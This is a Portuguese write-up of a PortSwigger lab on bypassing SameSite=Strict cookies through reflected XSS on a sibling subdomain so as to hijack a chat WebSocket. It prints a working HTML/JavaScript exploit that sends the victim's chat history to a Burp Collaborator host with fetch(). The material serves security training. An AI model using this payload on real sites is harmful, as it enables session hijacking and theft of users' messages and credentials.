# Lab 09 — SameSite Strict Bypass via Sibling Domain (CSWSH)

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-sibling-domain
**Categoria:** CSRF

## Objetivo

Usar XSS em subdomínio irmão para contornar SameSite=Strict e realizar Cross-Site WebSocket Hijacking (CSWSH).

## Vulnerabilidade

O chat usa WebSocket sem tokens CSRF no handshake. Os cookies são SameSite=Strict, mas o domínio `cms-LAB-ID.web-security-academy.net` é um subdomínio irmão — mesma "site" (eTLD+1), então requisições de lá são **same-site**. O parâmetro `username` nesse CMS é vulnerável a XSS refletido.

## Passos para resolver

1. Identificar o endpoint WebSocket `/chat` e confirmar ausência de tokens no handshake
2. Confirmar XSS no parâmetro `username` do CMS irmão
3. Configurar Burp Collaborator para receber os dados exfiltrados
4. Montar exploit e entregar à vítima — o histórico do chat (com credenciais) chega ao Collaborator

## Exploit / Payload

```html
<script>
  // Passo 1: Criar o payload CSWSH como string
  var cswshPayload = `
    var ws = new WebSocket('wss://SEU-LAB-ID.web-security-academy.net/chat');
    ws.onopen = function() {
      ws.send("READY");
    };
    ws.onmessage = function(event) {
      fetch('https://SEU-COLABORADOR.oastify.com', {
        method: 'POST',
        mode: 'no-cors',
        body: event.data
      });
    };
  `;

  // Passo 2: Injetar via XSS no subdomínio irmão (same-site)
  // Os cookies SameSite=Strict são incluídos pois a origem é same-site
  document.location = "https://cms-SEU-LAB-ID.web-security-academy.net/login?username="
    + encodeURIComponent("<script>" + cswshPayload + "<\/script>")
    + "&password=x";
</script>
```

## Por que funciona

O modelo SameSite classifica origens pela definição de "site" baseada em eTLD+1 (domínio registrável). Dois subdomínios do mesmo domínio pai são considerados "same-site" entre si: `cms-LABID.web-security-academy.net` e `LABID.web-security-academy.net` compartilham o mesmo eTLD+1 (`web-security-academy.net`). Ao injetar XSS no subdomínio CMS via o parâmetro `username` vulnerável, o código malicioso executa em contexto same-site, fazendo com que o navegador inclua os cookies SameSite=Strict ao estabelecer a conexão WebSocket com o domínio principal. Como o handshake não possui token CSRF, a conexão é aceita com a sessão da vítima, permitindo exfiltrar todo o histórico do chat.
